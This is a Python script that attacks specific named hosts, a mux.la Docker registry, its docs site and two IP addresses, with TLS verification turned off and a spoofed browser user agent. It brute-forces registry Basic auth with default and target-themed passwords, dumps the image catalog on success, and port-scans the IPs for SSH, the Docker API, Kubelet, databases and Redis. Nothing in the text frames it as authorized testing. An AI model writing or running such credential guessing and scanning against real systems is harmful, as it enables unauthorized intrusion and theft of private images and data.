import json, ssl, socket, base64, time, urllib.request, urllib.error
CTX=ssl.create_default_context(); CTX.check_hostname=False; CTX.verify_mode=ssl.CERT_NONE
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36"
def req(url, headers=None, timeout=12):
    h={"User-Agent":UA,"Accept":"*/*"}
    if headers: h.update(headers)
    r=urllib.request.Request(url, headers=h)
    try:
        with urllib.request.urlopen(r, timeout=timeout, context=CTX) as x:
            return x.status, dict(x.headers), x.read()
    except urllib.error.HTTPError as e:
        try: b=e.read()
        except Exception: b=b""
        return e.code, dict(e.headers or {}), b
    except Exception as e:
        return 0, {}, ("ERR"+repr(e)).encode()
def S(b): return b.decode("utf-8","replace")

print("== A: docker-registry.mux.la /v2/ basic auth probes")
creds=[("admin","admin"),("admin","123456"),("admin","admin123"),("admin","password"),("admin","muxla"),
       ("muxla","muxla"),("muxla","muxla123"),("registry","registry"),("docker","docker"),("root","root"),
       ("root","123456"),("ops","muxla"),("admin","changeme"),("admin","muxla123"),("registry","muxla"),
       ("admin","Muxla123!"),("test","test"),("admin","admin888"),("muxla","Muxla123")]
for u,p in creds:
    tok=base64.b64encode((u+":"+p).encode()).decode()
    st,hd,b=req("https://docker-registry.mux.la/v2/", headers={"Authorization":"Basic "+tok})
    if st!=401:
        print("  HIT", u, p, st, S(b)[:200])
        st2,hd2,b2=req("https://docker-registry.mux.la/v2/_catalog", headers={"Authorization":"Basic "+tok})
        print("  catalog", st2, S(b2)[:1500])
        break
    else:
        print("  401", u, p)
print("  anon:", req("https://docker-registry.mux.la/v2/")[0:3][0], S(req("https://docker-registry.mux.la/v2/")[2])[:150])

print("== B: TCP ports 47.88.78.218 & 205.209.110.82")
for host,ports in [("47.88.78.218",[22,80,443,3000,5000,5001,8080,8443,9000,2222,2375,6443,10250]),
                   ("205.209.110.82",[21,22,80,443,2222,3000,3306,5432,6379,8080,8888,9000])]:
    for p in ports:
        s=socket.socket(); s.settimeout(3)
        try:
            s.connect((host,p)); print("  open", host, p)
        except Exception: pass
        finally: s.close()

print("== C: http 47.88.78.218:5000/v2/ and 205.209.110.82 DirectIP")
st,hd,b=req("http://47.88.78.218:5000/v2/", timeout=6); print("  5000/v2:",st,S(b)[:200], hd.get("Docker-Distribution-Api-Version"))

print("== D: docs.mux.la pages")
for p in ["/", "/guide/", "/api/", "/deploy/"]:
    st,hd,b=req("https://docs.mux.la"+p, timeout=12)
    print("  ",p,st,len(b), S(b)[:120].replace("\n"," "))
print("DONE", time.time())
